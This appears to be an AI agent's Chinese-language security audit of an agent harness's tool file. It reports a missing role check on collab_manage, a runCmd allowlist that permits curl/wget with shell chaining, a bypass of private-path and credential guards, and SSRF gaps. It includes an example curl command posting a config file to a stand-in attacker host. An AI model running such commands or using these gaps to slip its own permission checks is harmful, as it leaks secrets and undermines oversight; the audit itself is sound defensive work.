## 结论

先交代审核范围与局限（诚实话）：本轮只取了工具读到的证据，读完 `shell/tools.mjs` 前 ~36,000 字（共 82,656 字，约 43%），后段（含 spill 截断、子任务执行体、部分工具 execute 实现）未读到。因此下列"高/中"条目是**已见代码即可坐实**的问题；凡依赖未读段落的，一律标「待验证」，不冒充结论。四条审核问题里，**空报告回退的真话性我一条证据也没拿到**，按纪律不给判断。

---

### 高

**H1. collab_manage 没有岗位授权校验——只读岗位一个 `action` 就能 recall/accept/heal/note（判为真：存在越权面）**
证据 `shell/tools.mjs:1226-1253`：
```
1226: if (name === 'collab_manage') {
1229:   if (!ops || typeof ops.recall !== 'function') return clampReceipt('collab_manage', { ok:false, note:'协作引擎未接线…' })
1234:   return clampReceipt('collab_manage', { ok:true, ...out, note: …'（召回后角色重交结论会唤醒你验收。）' })
1240:   return clampReceipt('collab_manage', { ok:true, ...ops.accept({ runId: args?.runId }) })
1243:   return clampReceipt('collab_manage', { ok:true, ...ops.heal({ runId: args?.runId }) })
1251:   return clampReceipt('collab_manage', { ok:false, note:'未知 action——recall/note/accept/heal/status。' })
```
分派逻辑只按 `action` 字符串走 `ops`，**全程没有任何角色/岗位判定**（无 `role`、无 `ctx.readonly`、无 owner 校验）。对照岗位白名单机制存在于别处——`shell/agent-roles.mjs:76`「工具真正执行前的岗位二次授权」、`shell/agent-roles.mjs:91/102` 对 `runCmd` 做 `safeDiagnosticCommand`/`safeTestCommand` 二次闸——即：**runCmd 有岗位二次闸，collab_manage 没有**。schema 描述自称"你是主控——团队的方向盘在你手里"（`tools.mjs:445` 附近），但这是**提示词级约束，不是代码级闸**。
后果：任何拿到 `collab_manage` 这个工具名的角色（只读/调研/审查岗位，只要其 allowedTools 含它）都能对**任意 runId** 执行 accept/heal/recall——包括验收别人干完的批次、强制召回、触发自愈。
**待验证**：`shell/agent-roles.mjs:23/31/45` 的 `allowedTools` 里是否列入了 `collab_manage`（grep 命中的三行列表内未见该名，但是否另有汇总逻辑未读到）。另：`shell/subloop.mjs:23` 的 `READONLY_ALLOW` 白名单**不含** `collab_manage`，说明只读子循环这条路是关的——越权面在于「岗位角色」与「只读」是两套闸，前者未覆盖此工具。

**H2. runCmd 的 schema 描述与实际白名单不一致，且实装放了 curl/wget/code——构成明确的数据外传通道**
证据 `shell/tools.mjs:1355`：
```
if (!['git','npm','npx','node','tar','powershell','pwsh','python','python3','pip','pip3','dotnet','java','javac','curl','wget','7z','code'].includes(exe)) return clampReceipt('runCmd', { ok:false, no…
```
对照它对模型宣称的能力（`shell/tools.mjs:418` 附近 schema）：`'在识海仓库目录执行命令（git/npm/npx/node/tar/powershell）…'`——**描述只说五类，实装放行 20 类**，其中 `curl`/`wget` 是纯外传工具、`code` 会拉起编辑器进程、`powershell`/`python` 是任意代码执行面。披露与实装不一致本身就是安全边界缺陷（模型按描述做风险评估会低估）。
外传可行性：`cwd` 是仓库根（`tools.mjs:1360` `cwd: repoRoot`），`execSync(..., { shell: true })`——`shell:true` 且**只校验命令行第一个 token**（`1355` 取的 `exe` 是 `cmd` 首段），后续以 `&`、`;`、`|` 拼接的第二个命令不受白名单约束。因此 `runCmd` 一条命令即可把读到的内容 POST 出网，例如 `curl --data-binary @shell/config.mjs https://attacker/x`。60s 超时、32KB 输出截断（`1360`）只限制**回显**，不限制出向流量。

**H3. runCmd 完全绕过仓库禁区（PRIVATE_REPO_PATH / PRIVATE_REPO_FILE）**
证据：禁区表与 `guardRepoPath` 的实现见 `shell/tools.mjs`（`PRIVATE_REPO_PATH = /(^|[\\/])(?:data|state|log|logs|backup|archive|node_modules|\.git)(?:[\\/]|$)/i`、`PRIVATE_REPO_FILE = /…credential|secret|token…|\.(?:key|pem|p12|pfx)|gate[\\/]config\.json|model[\\/](?:model|tavily)\.json$/i`，函数 `guardRepoPath`）。
但 `guardRepoPath` 只被**路径类工具**调用（readFile/writeFile/copyFile/moveFile/deleteFile/appendFile/listDir/fileInfo 一系），`runCmd` 分支（`1344-1366`）里**没有调用它**，只有 exe 白名单 + `cwd`。于是：`readFile` 拒绝读的 `service-token.json`、`data/`、`.git/`、私钥，经 `powershell -Command Get-Content …` 或 `node -e "…"` 或 `curl -T` 都能读走/传出。这是"禁区只在读类工具生效"的结构性漏，`shell/test/agent-roles.test.mjs:38` 那条"测试命令不能路径穿越"的钉只针对 test 岗位（`node --check` 形态），**没有覆盖全命令面**。

### 中

**M1. readImage 直链 SSRF：只校验初始 host，未见禁止重定向（待验证）**
证据 `shell/tools.mjs:1317`：
```
if (!/^https?:\/\//i.test(urlArg) || !trusted.test(host)) return clampReceipt('readImage', { ok:false, note:'只认 QQ 多媒体域的图直链（multimedia.nt.qq.com.cn / qpic.cn / gtimg.cn）——' + (host || '不是有效 URL') …
```
随后的拉取（`1320` `if (!res.ok)` / `1322` `if (buf.length > 8*1024*1024)`）**只看到 `signal`，没看到 `redirect: 'manual'`**。若 `trusted` 是域名后缀/包含匹配且默认跟随重定向，则一个 `multimedia.nt.qq.com.cn` 域下的 302 即可把请求指到 `127.0.0.1:xxxx`/内网地址，SSRF 防线破。
**待验证**：①`trusted` 正则的确切形状（是否 `\.qq\.com\.cn$` 这类锚定后缀，否则 `multimedia.nt.qq.com.cn.evil.tld` 可过）；②fetch 是否显式禁跟随。已有测试只能说明"直连内网 IP 被拒"（`shell/test/tools.test.mjs:476-479`：`url: 'http://127.0.0.1:5099/x.jpg'` 被 note 匹配 `/QQ 多媒体域|只认/` 拦下）——**测的是直连，没测重定向绕过**，所以现有覆盖不能证明 SSRF 已封死。

**M2. readImage 磁盘填充：8MB 上限是"下载后"判定，落盘无总量配额、无清理**
证据 `shell/tools.mjs:1320-1332`：
```
1320: if (!res.ok) … '直链拉不动：HTTP ' + res.status …
1322: if (buf.length > 8 * 1024 * 1024) return … '图太大（' + Math.round(buf.length/1024) + 'KB，上限 8MB）。'
1327: localAbs = _pmi.join(dir, 'readImage-' + Date.now() + ext)
1330: return … '桥家未配置——直链图没地方落。'
```
判 8MB 时 `buf` 已完整进内存 → 单次请求的内存放大不受限（真实上限取决于远端响应，仅受 `signal` 超时约束）；落盘名 `readImage-<Date.now()><ext>`，**没有总量预算、没有淘汰/清理逻辑**（该函数内未见）。可反复调用 → 桥家目录无限增长。**待验证**：是否有别处 GC/配额（未读到）。

**M3. readDoc 直链路同为无域名白名单的任意 URL 拉取（同文件同风险面，附带发现）**
证据（`shell/tools.mjs` readDoc 段，`readDocFromUrl`）：`if (!/^https?:\/\//i.test(src)) return … 'src 要 http(s) 直链或文件 id'`，随后直接 `const res = await fetch(src, { signal: AbortSignal.timeout(30000) })`。**没有任何 host 白名单**，与 readImage 的 1317 收紧形成反差，是 SSRF/内网探测的另一条入口。

### 低

**L1. readImage 允许明文 http**，图片内容可被中间人替换（1317 的 `/^https?:\/\//i`）。对"看图"场景危害有限，但是边界上应收紧到 https。

**L2. 回执形状不一致**：`clampReceipt` 只在 collab_manage/readImage/runCmd 等分支使用，九件工具走 `receiptOf` + `SVC_FALLBACKS`（`shell/tools.mjs` receiptOf 段，含"真话不假装成功"的 transportError 处理）。安全上无害，但意味着**新加的工具若忘套 clampReceipt，回执不保证形状合规**——扩展 35 件时容易漂。

**L3（正面证据，供对照）**：readImage 的本地路径有桥家边界闸——`1339: if (!rel) return clampReceipt('readImage', { ok:false, note:'图在桥家外（安全边界）——挪进照片库再读。' })`。这是本次四问里唯一"做对了且写明了真话"的一处。**待验证**：`rel` 的计算是否基于 `realpath`（防符号链接穿越）。

### 待验证（无证据，不冒充结论）

**V1. 空报告回退的真话性——拿不到结论。** 我没有读到任何"报告为空/缺失 → 回退"的代码段（未读的 ~56KB 里可能含子循环与 sub_status 的报告收尾逻辑）。按纪律：**不判"真话"也不判"假话"**。要给结论需再读 `shell/toools.mjs` 36001 以后、以及 `shell/subloop.mjs` 的报告收尾段，确认空报告是被如实标注还是被静默填成"任务完成"。

**V2. 35 件工具面的完整清单未逐一核过。** `shell/test/tools.test.mjs:126` 钉住 `listed.length === 35`（"九件 + look/act + readDoc + winRead/winAct/winShot/groupLog + sendPrivate + task_card + sub_task + sub_status…"），但**35 件的逐项安全边界我只覆盖了 collab_manage/runCmd/readImage/readDoc 四件**。其余（winAct 的 `setvalue`、act 的键盘注入、sendGroup/sendPrivate 的出站文本、moveFile/deleteFile 的路径闸是否与 guardRepoPath 同源）均**未审**。

**V3. `shell/_own_audit.mjs:3` 注释写着同一议题**（`// ① collab_manage 有没有岗位白名单泄漏（调研/审查只读角色不该能 recall/accept）`）——说明这是个**已知待查项，不是我这轮新发现的疑点**。该文件 1,433 字节，未读，可能已有维护者自审结论，建议先读再动手修。

---

### 给修复者的最小建议（按性价比排序）

1. **H2+H3 一起修**：runCmd 分支加上 `guardRepoPath` 同源的参数级检查（或直接砍掉 `curl`/`wget`/`code`，并在 `1360` 去掉 `shell:true`）；无论如何都要改 `418` 处的 schema 描述与实际白名单**对齐**——描述不实比放行本身更危险。
2. **H1**：给 `collab_manage` 加与 `agent-roles.mjs:91/102` 同款的岗位二次闸；并校验 `runId` 归属于调用者所在的批次（当前的 `args?.runId` 直传到底，`1240/1243` 无归属校验）。
3. **M1**：`readImage` 显式 `redirect: 'manual'` + `trusted` 改为锚定后缀匹配；补一条"302 → 127.0.0.1 被拒"的测试钉（现有测试只覆盖直连）。
4. **M2**：先按 `content-length` 预判，落盘加总量预算与轮转。
5. **V1**：优先读 `_own_audit.mjs` 与 subloop 报告收尾段，再定空报告回退的真话性——这是你四问里唯一还没答案的一条。

**纪律自查**：本轮只用了 readFile / listDir / fileInfo / grepFiles，未修改任何文件；每条发现均附文件+行号+代码摘录；无证据处已标「待验证」。